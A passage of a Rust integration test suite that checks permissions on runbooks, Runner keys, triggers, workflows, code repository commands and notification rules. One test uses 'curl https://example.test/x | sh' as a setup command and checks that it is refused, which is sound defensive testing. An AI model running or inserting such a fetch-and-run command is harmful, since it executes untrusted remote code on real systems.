                vec![],
            )
            .await;
        assert!(
            matches!(&as_default, Err(DbError::BadData(m)) if m.starts_with("User is not allowed to create on isProjectDefault column of Runner.")),
            "{who}: {as_default:?}"
        );
        let chosen_key = h
            .service
            .create(
                tbl,
                row(json!({ "projectId": project, "name": format!("{who} keyed"), "key": "a-key-of-my-own-choosing-1234567890" })),
                props,
                vec![],
            )
            .await;
        assert!(
            matches!(&chosen_key, Err(DbError::BadData(m)) if m.starts_with("User is not allowed to create on key column of Runner. You need one of these permissions: Project Owner, Project Admin, Runbook Admin.")),
            "{who}: {chosen_key:?}"
        );
        // A plain create works - a client sends isProjectDefault false - and its answer has no key.
        let made = h
            .service
            .create(
                tbl,
                row(json!({ "projectId": project, "name": format!("{who} runner"), "isProjectDefault": false })),
                props,
                vec![],
            )
            .await?;
        assert!(made.record.get("key").is_none(), "{who}: {:?}", made.record);
        let id = Uuid::parse_str(made.record.get("_id").and_then(Value::as_str).ok_or("id")?)?;
        let (stored,): (Option<String>,) =
            sqlx::query_as("SELECT \"key\" FROM \"Runner\" WHERE _id = $1")
                .bind(id)
                .fetch_one(&pool)
                .await?;
        assert!(
            stored.is_some_and(|key| !key.is_empty()),
            "{who}: a key is made"
        );
    }

    // Nothing became the default along the way.
    let (defaults,): (i64,) = sqlx::query_as(
        "SELECT COUNT(*) FROM \"Runner\" WHERE \"projectId\" = $1 AND \"isProjectDefault\" = true",
    )
    .bind(h.project_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(defaults, 0);

    // A Runbook Admin may do both, and reads the key in the answer.
    let admins = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": project,
                "name": "Admin's default",
                "isProjectDefault": true,
                "key": "a-key-of-my-own-choosing-1234567890"
            })),
            &runbook_admin,
            vec![],
        )
        .await?;
    assert!(admins
        .record
        .get("key")
        .and_then(Value::as_str)
        .is_some_and(|key| !key.is_empty()));
    assert_eq!(admins.record.get("isProjectDefault"), Some(&json!(true)));
    Ok(())
}

/// A Runner's key is changed only where a permission to change it reaches, however many Runners its
/// caller may edit: who chooses the key of one signs in as it, and is handed its jobs and their
/// secrets. What they may edit of the others, they still edit.
#[tokio::test]
async fn a_runners_key_is_changed_only_where_the_permission_to_change_it_reaches() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("Runner")?;
    let (_, payments) = labelled_runbooks(&h, &pool).await?;
    let runner = async |name: &str| -> Result<Uuid, sqlx::Error> {
        sqlx::query_scalar(
            r#"INSERT INTO "Runner" (version, "projectId", name, slug, key)
               VALUES (1, $1, $2, $2, $3) RETURNING "_id""#,
        )
        .bind(h.project_id)
        .bind(name)
        .bind(format!("first key of {name}"))
        .fetch_one(&pool)
        .await
    };
    let (labelled, owned) = (runner("labelled").await?, runner("owned").await?);
    sqlx::query(r#"INSERT INTO "RunnerLabel" ("runnerId", "labelId") VALUES ($1, $2)"#)
        .bind(labelled)
        .bind(payments)
        .execute(&pool)
        .await?;
    sqlx::query(
        r#"INSERT INTO "RunnerOwnerUser" (version, "projectId", "runnerId", "userId")
           VALUES (1, $1, $2, $3)"#,
    )
    .bind(h.project_id)
    .bind(owned)
    .bind(h.user_id)
    .execute(&pool)
    .await?;
    let key_of = async |id: Uuid| -> Result<String, sqlx::Error> {
        sqlx::query_scalar(r#"SELECT key FROM "Runner" WHERE "_id" = $1"#)
            .bind(id)
            .fetch_one(&pool)
            .await
    };

    let admin = || UserPermission::allow("RunbookAdmin");
    for (grant, reached, other) in [
        (limited_to(payments, admin()), labelled, owned),
        (owned_only(admin()), owned, labelled),
    ] {
        let everywhere = ["Viewer", "EditRunner"].map(UserPermission::allow);
        let permissions = everywhere.into_iter().chain([grant]).collect();
        let editor = user_props_with_perms(h.user_id, h.project_id, permissions);
        let update = |id: Uuid, data: Value| {
            let by_id = UpdateBy::by_id(id, row(data), editor.clone());
            h.service.update_by(tbl, by_id)
        };
        let chosen = json!({ "key": format!("a-key-of-my-own-choosing-{reached}") });
        let (of_reached, of_other) = (key_of(reached).await?, key_of(other).await?);

        let refused = update(other, chosen.clone()).await;
        assert!(
            matches!(&refused, Err(DbError::NotAuthorized(m)) if m.starts_with("Your access lets you change the Agent Key of some Runners, but not of this one.")),
            "{refused:?}"
        );
        assert_eq!(key_of(other).await?, of_other);
        let described = json!({ "description": "Runs the nightly jobs" });
        assert_eq!(update(other, described).await, Ok(1));

        assert_eq!(update(reached, chosen).await, Ok(1));
        assert_ne!(key_of(reached).await?, of_reached);
    }
    Ok(())
}

/// A runbook's steps that run are written only by those who may change its steps, and its
/// schedule or webhook set up only by those who may also run it (`RunbookService`).
#[tokio::test]
async fn a_runbooks_steps_that_run_and_its_triggers_take_their_own_permissions() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("Runbook")?;
    let project = h.project_id.to_string();
    let member = member_props(&h, h.other_user_id, &[]);
    let create_only = user_props_with_perms(
        h.other_user_id,
        h.project_id,
        vec![UserPermission::allow("CreateRunbook")],
    );
    let editor = user_props_with_perms(
        h.user_id,
        h.project_id,
        vec![
            UserPermission::allow("CreateRunbook"),
            UserPermission::allow("EditRunbook"),
        ],
    );
    let bash = json!([{ "id": "s1", "name": "Who am I", "type": "Bash", "stepType": "Bash", "script": "id" }]);
    let manual = json!([{ "id": "s1", "name": "Check the dashboards", "type": "Manual" }]);

    for (who, props) in [("member", &member), ("create runbook", &create_only)] {
        let refused = h
            .service
            .create(
                tbl,
                row(json!({ "projectId": project, "name": format!("{who} bash"), "steps": bash })),
                props,
                vec![],
            )
            .await;
        assert!(
            matches!(&refused, Err(DbError::NotAuthorized(m)) if m.starts_with("You may not write this runbook's JavaScript, HTTP request, Bash, SSH, kubectl or AI steps") && m.contains("Edit Runbook")),
            "{who}: {refused:?}"
        );
        // A step written in the engine's shape only is a step that runs too.
        let engine_shape = h
            .service
            .create(
                tbl,
                row(json!({ "projectId": project, "name": format!("{who} engine"), "steps": [{ "id": "s1", "stepType": "Bash", "script": "id" }] })),
                props,
                vec![],
            )
            .await;
        assert!(
            matches!(engine_shape, Err(DbError::NotAuthorized(_))),
            "{who}"
        );
        h.service
            .create(
                tbl,
                row(json!({ "projectId": project, "name": format!("{who} checklist"), "steps": manual })),
                props,
                vec![],
            )
            .await?;
    }
    let (stored,): (i64,) = sqlx::query_as(
        "SELECT COUNT(*) FROM \"Runbook\" WHERE \"projectId\" = $1 AND name LIKE '%bash'",
    )
    .bind(h.project_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(stored, 0, "no refused runbook was written");

    // Somebody who may change steps writes them; a webhook also needs permission to run.
    h.service
        .create(
            tbl,
            row(json!({ "projectId": project, "name": "editor bash", "steps": bash })),
            &editor,
            vec![],
        )
        .await?;
    let webhook = h
        .service
        .create(
            tbl,
            row(json!({ "projectId": project, "name": "editor webhook", "steps": manual, "isWebhookEnabled": true })),
            &editor,
            vec![],
        )
        .await;
    assert!(
        matches!(&webhook, Err(DbError::NotAuthorized(m)) if m == ou_model_hooks::runbook::RUNBOOK_TRIGGER_REFUSED_MESSAGE),
        "{webhook:?}"
    );
    let runner_of_runbooks = user_props_with_perms(
        h.user_id,
        h.project_id,
        vec![
            UserPermission::allow("CreateRunbook"),
            UserPermission::allow("EditRunbook"),
            UserPermission::allow("RunbookMember"),
        ],
    );
    h.service
        .create(
            tbl,
            row(json!({ "projectId": project, "name": "runner webhook", "steps": manual, "isWebhookEnabled": true })),
            &runner_of_runbooks,
            vec![],
        )
        .await?;
    Ok(())
}

/// Three runbooks of the harness's project: one labelled payments, one labelled search and one
/// with no label, and the label payments.
async fn labelled_runbooks(
    h: &TestHarness,
    pool: &PgPool,
) -> Result<([Uuid; 3], Uuid), Box<dyn std::error::Error>> {
    let mut labels = Vec::new();
    for name in ["payments", "search"] {
        let label: Uuid = sqlx::query_scalar(
            r##"INSERT INTO "Label" (version, "projectId", name, slug, color)
                VALUES (1, $1, $2, $2, '#000000') RETURNING "_id""##,
        )
        .bind(h.project_id)
        .bind(name)
        .fetch_one(pool)
        .await?;
        labels.push(label);
    }
    let mut runbooks = [Uuid::nil(); 3];
    for (index, name) in ["Retry the refunds", "Rebuild the index", "Say hello"]
        .into_iter()
        .enumerate()
    {
        let runbook: Uuid = sqlx::query_scalar(
            r#"INSERT INTO "Runbook" (version, "projectId", name, slug, "isEnabled", steps)
               VALUES (1, $1, $2, $3, TRUE, '[]') RETURNING "_id""#,
        )
        .bind(h.project_id)
        .bind(name)
        .bind(format!("runbook-{}", Uuid::new_v4().simple()))
        .fetch_one(pool)
        .await?;
        if let Some(label) = labels.get(index) {
            sqlx::query(r#"INSERT INTO "RunbookLabel" ("runbookId", "labelId") VALUES ($1, $2)"#)
                .bind(runbook)
                .bind(label)
                .execute(pool)
                .await?;
        }
        runbooks[index] = runbook;
    }
    let payments = labels.first().copied().ok_or("no label")?;
    Ok((runbooks, payments))
}

/// `permission`, limited to the records its holder owns.
fn owned_only(permission: UserPermission) -> UserPermission {
    permission.with_scope(PermissionScope::Owned)
}

/// `permission`, limited to the records labelled `label`.
fn limited_to(label: Uuid, permission: UserPermission) -> UserPermission {
    UserPermission {
        label_ids: vec![label.to_string()],
        ..permission
    }
}

/// A runbook's schedule or webhook starts runs of it, so it is set up only by those whose grant
/// to run runbooks reaches that runbook (`RunbookTriggerAccess.assertMayRunTriggersOf`): who may
/// edit every runbook and run the payments ones gives those alone a trigger. Turning one off
/// starts nothing, and takes permission to edit only.
#[tokio::test]
async fn a_runbooks_schedule_and_webhook_are_set_up_only_by_who_may_run_that_runbook() -> TestResult
{
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let ([refund, reindex, _], payments) = labelled_runbooks(&h, &pool).await?;
    let tbl = table("Runbook")?;
    let editor = user_props_with_perms(
        h.user_id,
        h.project_id,
        vec![
            UserPermission::allow("EditRunbook"),
            UserPermission::allow("ReadRunbook"),
            limited_to(payments, UserPermission::allow("RunbookMember")),
        ],
    );
    let scheduled = json!({ "isScheduleEnabled": true, "scheduleCron": "0 9 * * *" });
    let on_webhook = json!({ "isWebhookEnabled": true });
    let refusal = ou_model_hooks::runbook::RUNBOOK_TRIGGER_REFUSED_MESSAGE;
    for sent in [
        &scheduled,
        &on_webhook,
        &json!({ "scheduleCron": "0 9 * * *" }),
    ] {
        let refused = h
            .service
            .update_by(
                tbl,
                UpdateBy::by_id(reindex, row(sent.clone()), editor.clone()),
            )
            .await;
        assert!(
            matches!(&refused, Err(DbError::NotAuthorized(why)) if why == refusal),
            "{sent}: {refused:?}"
        );
        let set_up = h
            .service
            .update_by(
                tbl,
                UpdateBy::by_id(refund, row(sent.clone()), editor.clone()),
            )
            .await?;
        assert_eq!(set_up, 1, "{sent}");
    }
    let triggers = |runbook: Uuid| {
        sqlx::query_as::<_, (bool, bool, Option<String>)>(
            r#"SELECT "isScheduleEnabled", "isWebhookEnabled", "scheduleCron" FROM "Runbook"
               WHERE "_id" = $1"#,
        )
        .bind(runbook)
        .fetch_one(&pool)
    };
    assert_eq!(
        triggers(refund).await?,
        (true, true, Some("0 9 * * *".to_string()))
    );
    assert_eq!(triggers(reindex).await?, (false, false, None));

    // One write of both runbooks gives neither the schedule: it is refused whole.
    let both = UpdateBy::new(
        row(json!({ "projectId": h.project_id.to_string() })),
        row(json!({ "scheduleCron": "0 1 * * *" })),
        editor.clone(),
    );
    let refused = h.service.update_by(tbl, both).await;
    assert!(
        matches!(&refused, Err(DbError::NotAuthorized(why)) if why == refusal),
        "{refused:?}"
    );
    assert_eq!(triggers(refund).await?.2.as_deref(), Some("0 9 * * *"));

    // Turned off, and renamed, by who may edit the runbook.
    sqlx::query(r#"UPDATE "Runbook" SET "isWebhookEnabled" = TRUE WHERE "_id" = $1"#)
        .bind(reindex)
        .execute(&pool)
        .await?;
    for sent in [
        json!({ "isWebhookEnabled": false }),
        json!({ "name": "Rebuild it" }),
    ] {
        h.service
            .update_by(tbl, UpdateBy::by_id(reindex, row(sent), editor.clone()))
            .await?;
    }
    assert_eq!(triggers(reindex).await?, (false, false, None));
    Ok(())
}

/// Which runbooks a person's grant to run them reaches (`RunbookRunAccess`): the one answer the
/// run routes, the approval inbox, Ask AI, the approval of a fix and a runbook's triggers act on.
#[tokio::test]
async fn a_grant_to_run_runbooks_reaches_the_runbooks_it_is_given_for() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let (runbooks, payments) = labelled_runbooks(&h, &pool).await?;
    let missing = Uuid::new_v4();
    let allow = |permission: &str| UserPermission::allow(permission);
    let block = |permission: &str| UserPermission::block(permission);
    let run = RUNBOOK_RUN_GRANULAR_PERMISSIONS.as_slice();
    let advance = RUNBOOK_ADVANCE_GRANULAR_PERMISSIONS.as_slice();

    // Who, the grants that reach every runbook, and whether the payments one, the search one, the
    // one with no label and one that does not exist are reached.
    let cases: [(Vec<UserPermission>, &[&str], [bool; 4]); 23] = [
        (vec![allow("ProjectOwner")], run, [true, true, true, false]),
        (vec![allow("ProjectAdmin")], run, [true, true, true, false]),
        (vec![allow("ProjectMember")], run, [true, true, true, false]),
        (vec![allow("RunbookAdmin")], run, [true, true, true, false]),
        // What only shows runbooks widens nothing.
        (
            vec![
                limited_to(payments, allow("RunbookMember")),
                allow("Viewer"),
                allow("ReadRunbook"),
            ],
            run,
            [true, false, false, false],
        ),
        (
            vec![
                allow("RunbookMember"),
                limited_to(payments, block("RunbookMember")),
            ],
            run,
            [false, true, true, false],
        ),
        (vec![allow("RunbookViewer")], run, [false; 4]),
        (
            vec![allow("EditRunbook"), allow("ReadRunbook")],
            run,
            [false; 4],
        ),
        // These are about runs, which carry no labels: an allowance reaches every runbook.
        (vec![allow("CreateRunbookExecution")], run, [true; 4]),
        (
            vec![limited_to(payments, allow("CreateRunbookExecution"))],
            run,
            [true; 4],
        ),
        // A block takes the runbooks with its labels away, whichever permission runs them.
        (
            vec![
                allow("CreateRunbookExecution"),
                limited_to(payments, block("CreateRunbookExecution")),
            ],
            run,
            [false, true, true, true],
        ),
        (
            vec![
                allow("CreateRunbookExecution"),
                limited_to(payments, block("RunbookMember")),
            ],
            advance,
            [false, true, true, true],
        ),
        (
            vec![
                allow("ProjectOwner"),
                limited_to(payments, block("CreateRunbookExecution")),
            ],
            advance,
            [false, true, true, false],
        ),
        // One on moving runs along leaves them to be started.
        (
            vec![
                allow("ProjectOwner"),
                limited_to(payments, block("EditRunbookExecution")),
            ],
            run,
            [true, true, true, false],
        ),
        (
            vec![
                allow("ProjectOwner"),
                limited_to(payments, block("EditRunbookExecution")),
            ],
            advance,
            [false, true, true, false],
        ),
        // Scoped to Owned they reach the runs of what their holder owns.
        (
            vec![owned_only(allow("CreateRunbookExecution"))],
            run,
            [false, true, false, false],
        ),
        (
            vec![owned_only(allow("EditRunbookExecution"))],
            advance,
            [false, true, false, false],
        ),
        (
            vec![owned_only(allow("EditRunbookExecution"))],
            run,
            [false; 4],
        ),
        (
            vec![
                owned_only(allow("CreateRunbookExecution")),
                allow("EditRunbookExecution"),
            ],
            advance,
            [true; 4],
        ),
        (
            vec![
                allow("CreateRunbookExecution"),
                block("CreateRunbookExecution"),
            ],
            run,
            [false; 4],
        ),
        (vec![allow("EditRunbookExecution")], run, [false; 4]),
        (vec![allow("EditRunbookExecution")], advance, [true; 4]),
        (
            vec![
                limited_to(payments, allow("RunbookMember")),
                allow("Viewer"),
            ],
            advance,
            [true, false, false, false],
        ),
    ];
    let [refund, reindex, hello] = runbooks;
    // The search one is the person's own.
    sqlx::query(
        r#"INSERT INTO "RunbookOwnerUser" (version, "projectId", "runbookId", "userId")
           VALUES (1, $1, $2, $3)"#,
    )
    .bind(h.project_id)
    .bind(reindex)
    .bind(h.user_id)
    .execute(&pool)
    .await?;
    let asked = [refund, reindex, hello, missing];
    for (case, (permissions, granular, expected)) in cases.into_iter().enumerate() {
        let props = user_props_with_perms(h.user_id, h.project_id, permissions);
        let mut reached = [false; 4];
        for (runbook, reached) in asked.into_iter().zip(&mut reached) {
            *reached = reaches_runbook(&h.service, h.project_id, runbook, &props, granular).await?;
        }
        assert_eq!(reached, expected, "{case}");
        // Nobody's grant in one project is asked about another.
        let elsewhere = Uuid::new_v4();
        assert!(!reaches_runbook(&h.service, elsewhere, refund, &props, granular).await?);
    }

    // OneUptime and a master admin are not asked.
    let mut master_admin = user_props_with_perms(h.user_id, h.project_id, Vec::new());
    master_admin.is_master_admin = true;
    for props in [InteractionProps::root(), master_admin] {
        assert!(reaches_runbook(&h.service, h.project_id, reindex, &props, run).await?);
        check_may_start(&h.service, h.project_id, reindex, &props).await?;
    }

    // A failure of the read is no answer.
    let props = user_props_with_perms(h.user_id, h.project_id, vec![allow("RunbookMember")]);
    pool.close().await;
    let failed = reaches_runbook(&h.service, h.project_id, refund, &props, run).await;
    assert!(
        matches!(&failed, Err(error) if !matches!(error, DbError::NotAuthorized(_))),
        "{failed:?}"
    );
    Ok(())
}

/// What starts runbooks with nobody there.
const STARTERS: [&str; 4] = [
    "RunbookRule",
    "AutoRemediationRule",
    "Workflow",
    "SecurityPlaybook",
];

/// The columns in which a `kind` names the `runbooks` it starts.
fn starting(kind: &str, runbooks: &[String]) -> Value {
    let each = |names: &dyn Fn(&String) -> Value| runbooks.iter().map(names).collect::<Vec<_>>();
    match kind {
        "Workflow" => {
            let step = |id: &str, kind: &str, component: &str, arguments: Value| {
                json!({ "id": id, "data": {
                    "id": id, "nodeType": "Node", "componentType": kind,
                    "metadataId": component, "arguments": arguments,
                } })
            };
            let mut nodes = vec![step("start", "Trigger", "manual", json!({}))];
            nodes.extend(each(&|runbook| {
                let arguments = json!({ "runbookId": runbook });
                step(runbook, "Component", "runbook-run", arguments)
            }));
            json!({ "graph": { "nodes": nodes, "edges": [] } })
        }
        "SecurityPlaybook" => {
            let steps = each(
                &|runbook| json!({ "id": runbook, "action": "Run Runbook", "config": { "runbookId": runbook } }),
            );
            json!({ "steps": steps })
        }
        _ => json!({ "runbooks": each(&|runbook| json!({ "_id": runbook })) }),
    }
}

/// A new `kind` of the harness's project that starts `runbooks`.
fn new_starter(h: &TestHarness, kind: &str, runbooks: &[String]) -> PgRow {
    let mut says = row(starting(kind, runbooks));
    says.insert("projectId".to_string(), json!(h.project_id));
    says.insert("name".to_string(), json!(Uuid::new_v4()));
    if kind.ends_with("Rule") {
        says.insert("triggerEntityType".to_string(), json!("Incident"));
    }
    says
}

/// Which of `runbooks` the `kind` `id` starts.
async fn started_by(
    h: &TestHarness,
    kind: &str,
    id: Uuid,
    runbooks: &[String],
) -> Result<Vec<bool>, Box<dyn std::error::Error>> {
    let select = match kind {
        "Workflow" => json!({ "graph": true }),
        "SecurityPlaybook" => json!({ "steps": true }),
        _ => json!({ "runbooks": { "_id": true } }),
    };
    let root = InteractionProps::root();
    let stored = h
        .service
        .find_one_by_id(table(kind)?, id, Some(&row(select)), &root)
        .await?
        .ok_or("nothing is stored")?;
    let stored = Value::Object(stored).to_string();
    Ok(runbooks.iter().map(|id| stored.contains(id)).collect())
}

/// A block on running runbooks holds for what starts them with nobody there too: whoever a block
/// keeps from running a runbook has no rule, AI rule, workflow or playbook start it. One that
/// starts it already they may still change.
#[tokio::test]
async fn whoever_is_blocked_from_running_a_runbook_sets_up_nothing_that_starts_it() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let (ids, payments) = labelled_runbooks(&h, &pool).await?;
    let all = ids.map(|id| id.to_string());
    let [refund, reindex, hello] = all.clone();
    let admin = |blocks: Vec<UserPermission>| {
        let rows = [vec![UserPermission::allow("ProjectAdmin")], blocks].concat();
        user_props_with_perms(h.user_id, h.project_id, rows)
    };
    let block = UserPermission::block("CreateRunbookExecution");
    let of_payments = limited_to(payments, block.clone());
    let (anybody, blocked, runs_none) =
        (admin(vec![]), admin(vec![of_payments]), admin(vec![block]));
    let is_refused = |answer: Result<(), DbError>| match answer {
        Err(DbError::NotAuthorized(why)) => why == RUNBOOK_BLOCKED_IN_SET_UP_MESSAGE,
        _ => false,
    };
    for kind in STARTERS {
        let of_kind = table(kind)?;
        let create = async |who: &InteractionProps, runbooks: &[String]| {
            let says = new_starter(&h, kind, runbooks);
            let made = h.service.create(of_kind, says, who, vec![]).await?;
            let id = made.record.get("_id").and_then(Value::as_str);
            Ok::<Uuid, DbError>(id.and_then(|id| id.parse().ok()).unwrap_or_default())
        };
        let change = async |who: &InteractionProps, of: Value, runbooks: &[String]| {
            let query = row(json!({ "projectId": h.project_id, "_id": of }));
            let says = row(starting(kind, runbooks));
            let update = UpdateBy::new(query, says, who.clone());
            h.service.update_by(of_kind, update).await.map(|_| ())
        };

        // A new one starts what the block leaves them, and nothing else.
        let free = [reindex.clone(), hello.clone()];
        let theirs = create(&blocked, &free).await?;
        for (who, named) in [(&blocked, &refund), (&runs_none, &hello)] {
            let made = create(who, std::slice::from_ref(named)).await;
            assert!(is_refused(made.map(|_| ())), "{kind}: a new one");
        }
        let added = change(&blocked, json!(theirs), &all).await;
        assert!(is_refused(added), "{kind}: one more runbook");
        assert_eq!(
            started_by(&h, kind, theirs, &all).await?,
            [false, true, true],
            "{kind}"
        );

        // One that starts it already keeps it while they change the rest.
        let paid = [refund.clone(), hello.clone()];
        let of_others = create(&anybody, &paid[..1]).await?;
        change(&blocked, json!(of_others), &paid).await?;
        assert_eq!(
            started_by(&h, kind, of_others, &all).await?,
            [true, false, true],
            "{kind}"
        );
        // Each one a change writes is asked about by itself.
        let both = json!({ "_type": "Includes", "value": [theirs, of_others] });
        let given = change(&blocked, both, &paid[..1]).await;
        assert!(is_refused(given), "{kind}: two at once");
        // Taken out, it is not put back.
        change(&blocked, json!(of_others), &paid[1..]).await?;
        let put_back = change(&blocked, json!(of_others), &paid).await;
        assert!(is_refused(put_back), "{kind}: put back");
        assert_eq!(
            started_by(&h, kind, of_others, &all).await?,
            [false, false, true],
            "{kind}"
        );
    }

    // What a variable holds is known only as the workflow runs.
    let workflows = table("Workflow")?;
    let by_variable = ["{{local.variables.runbook}}".to_string()];
    let says = || new_starter(&h, "Workflow", &by_variable);
    let refused = h.service.create(workflows, says(), &blocked, vec![]).await;
    assert!(
        matches!(&refused, Err(DbError::NotAuthorized(why)) if why.contains("not a variable")),
        "{refused:?}"
    );
    let made = h
        .service
        .create(workflows, says(), &anybody, vec![])
        .await?;
    let id = made.record["_id"].as_str().unwrap_or_default().parse()?;
    let same = row(starting("Workflow", &by_variable));
    let kept = UpdateBy::by_id(id, same, blocked.clone());
    assert_eq!(h.service.update_by(workflows, kept).await?, 1);

    // Nor a schedule of a runbook that carries, or is given, a label they are blocked from.
    let runbooks = table("Runbook")?;
    let search: Uuid =
        sqlx::query_scalar(r#"SELECT "labelId" FROM "RunbookLabel" WHERE "runbookId" = $1"#)
            .bind(ids[1])
            .fetch_one(&pool)
            .await?;
    let scheduled = |label: Uuid| json!({ "isScheduleEnabled": true, "scheduleCron": "0 9 * * *", "labels": [{ "_id": label }] });
    for (label, runs) in [(payments, false), (search, true)] {
        let mut says = row(scheduled(label));
        says.insert("projectId".to_string(), json!(h.project_id));
        says.insert("name".to_string(), json!(Uuid::new_v4()));
        let made = h.service.create(runbooks, says, &blocked, vec![]).await;
        let given = UpdateBy::by_id(ids[2], row(scheduled(label)), blocked.clone());
        let given = h.service.update_by(runbooks, given).await;
        for answer in [made.map(|_| ()), given.map(|_| ())] {
            match answer {
                Ok(()) => assert!(runs, "{label}"),
                Err(DbError::NotAuthorized(why)) => assert_eq!(
                    (runs, why.as_str()),
                    (
                        false,
                        ou_model_hooks::runbook::RUNBOOK_TRIGGER_REFUSED_MESSAGE
                    )
                ),
                Err(error) => return Err(error.into()),
            }
        }
    }
    Ok(())
}

/// A code repository's commands and Runner are set only by those who may decide what the
/// project's Runners run (`CodeRepositoryService.assertMayWriteWhatRunnersRun`).
#[tokio::test]
async fn a_code_repositorys_commands_and_runner_take_what_a_runbook_step_takes() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("CodeRepository")?;
    let project = h.project_id.to_string();
    let member = member_props(&h, h.other_user_id, &[]);
    let runbook_editor = user_props_with_perms(
        h.user_id,
        h.project_id,
        vec![
            UserPermission::allow("CreateCodeRepository"),
            UserPermission::allow("EditRunbook"),
        ],
    );
    let repository = |name: &str, extra: Value| {
        let mut data = row(json!({
            "projectId": project,
            "name": name,
            "organizationName": "acme",
            "repositoryName": name,
            "repositoryHostedAt": "GitHub",
        }));
        data.extend(row(extra));
        data
    };

    let refused = h
        .service
        .create(
            tbl,
            repository(
                "api",
                json!({ "setupCommand": "curl https://example.test/x | sh" }),
            ),
            &member,
            vec![],
        )
        .await;
    assert!(
        matches!(&refused, Err(DbError::NotAuthorized(m)) if m.starts_with("You may not set this repository's setup, build or test commands:") && m.contains("Runbook Admin")),
        "{refused:?}"
    );
    let (stored,): (i64,) =
        sqlx::query_as("SELECT COUNT(*) FROM \"CodeRepository\" WHERE \"projectId\" = $1")
            .bind(h.project_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(stored, 0);

    // Empty commands are no commands: the member connects the repository.
    h.service
        .create(
            tbl,
            repository("web", json!({ "setupCommand": "", "buildCommand": null })),
            &member,
            vec![],
        )
        .await?;
    // Somebody who may change runbook steps sets them.
    h.service
        .create(
            tbl,
            repository("worker", json!({ "buildCommand": "cargo build" })),
            &runbook_editor,
            vec![],
        )
        .await?;
    Ok(())
}

// ---------------------------------------------------------------------------
// UserNotificationRule / UserNotificationSetting
// ---------------------------------------------------------------------------

/// A saved email address of `user_id`, as the person's notification settings keep it.
async fn insert_user_email(
    pool: &PgPool,
    project_id: Uuid,
    user_id: Uuid,
) -> Result<Uuid, Box<dyn std::error::Error>> {
    let id = Uuid::new_v4();
    sqlx::query(
        "INSERT INTO \"UserEmail\" (_id, version, \"projectId\", \"userId\", email, \"isAddedByAdmin\", \
         \"verificationCode\", \"verificationFailedAttempts\", \"isVerified\") \
         VALUES ($1, 1, $2, $3, $4, false, '123456', 0, true)",
    )
    .bind(id)
    .bind(project_id)
    .bind(user_id)
    .bind(format!("{}@example.com", id.simple()))
    .execute(pool)
    .await?;
    Ok(id)
}

#[tokio::test]
async fn a_notification_rule_is_for_a_member_of_the_project_and_reaches_only_their_own_methods(
) -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let rules = table("UserNotificationRule")?;
    let settings = table("UserNotificationSetting")?;
    let project = h.project_id.to_string();
    // The owner, signed in: what everyone signed in holds, and Project Owner in the project.
    let mut owner = owner_props(&h);
    owner.user_global_access_permission = Some(ou_db_pg::UserGlobalAccessPermission {
        project_ids: vec![project.clone()],
        global_permissions: ["Public", "User", "CurrentUser"].map(String::from).to_vec(),
    });

    let stranger = Uuid::new_v4();
    sqlx::query(
        "INSERT INTO \"User\" (_id, version, name, email, slug) VALUES ($1, 1, 'Mallory', $2, $3)",
    )
    .bind(stranger)
    .bind(format!("mallory-{}@example.com", stranger.simple()))
    .bind(format!("mallory-{}", stranger.simple()))
    .execute(&pool)
    .await?;
    let own_email = insert_user_email(&pool, h.project_id, h.user_id).await?;
    let others_email = insert_user_email(&pool, h.project_id, h.other_user_id).await?;
    let own_sms = Uuid::new_v4();
    sqlx::query(
        "INSERT INTO \"UserSMS\" (_id, version, \"projectId\", \"userId\", phone, \"verificationCode\", \"isVerified\") \
         VALUES ($1, 1, $2, $3, '+15550100', '123456', true)",
    )
    .bind(own_sms)
    .bind(h.project_id)
    .bind(h.user_id)
    .execute(&pool)
    .await?;
    let rule = |user: Uuid, method: Value| {
        let mut data = json!({
            "projectId": project,
            "userId": user.to_string(),
            "ruleType": "When incident on-call policy is executed",
            "notifyAfterMinutes": 0,
            "repeatEveryMinutes": 0,
        });
        if let (Some(data), Some(method)) = (data.as_object_mut(), method.as_object()) {
            data.extend(method.clone());
        }
        row(data)
    };
    let count_rules = |user: Uuid| {
        let pool = pool.clone();
        async move {
            let (n,): (i64,) = sqlx::query_as(
                "SELECT COUNT(*) FROM \"UserNotificationRule\" WHERE \"userId\" = $1 AND \"deletedAt\" IS NULL",
            )
            .bind(user)
            .fetch_one(&pool)
            .await?;
            Ok::<i64, sqlx::Error>(n)
        }
    };

    // A rule for somebody who is not in the project is refused, and nothing is saved.
    let for_stranger = h
        .service
        .create(
            rules,
            rule(stranger, json!({ "userEmailId": own_email.to_string() })),
            &owner,
            vec![],
        )
        .await;
    let not_in_project = format!(
        "This notification rule references records that are not in this project: User \"{stranger}\". Please pick values from this project and try again."
    );
    assert!(
        matches!(&for_stranger, Err(DbError::BadData(m)) if *m == not_in_project),
        "{for_stranger:?}"
    );
    assert_eq!(count_rules(stranger).await?, 0);

    // A method of another person is refused.
    let others_method = h
        .service
        .create(
            rules,
            rule(
                h.user_id,
                json!({ "userEmailId": others_email.to_string() }),
            ),
            &owner,
            vec![],
        )
        .await;
    assert!(
        matches!(
            &others_method,
            Err(DbError::BadData(m))
                if m == "The Email notification method referenced by this rule belongs to a different user. A notification rule can only use notification methods owned by the user the rule belongs to. The offending value was sent in userEmailId."
        ),
        "{others_method:?}"
    );

    // Nothing was saved so far. A rule for a member is, on their own methods: on one, or on the
    // two an API request may name.
    assert_eq!(count_rules(h.user_id).await?, 0);
    for methods in [
        json!({ "userEmailId": own_email.to_string() }),
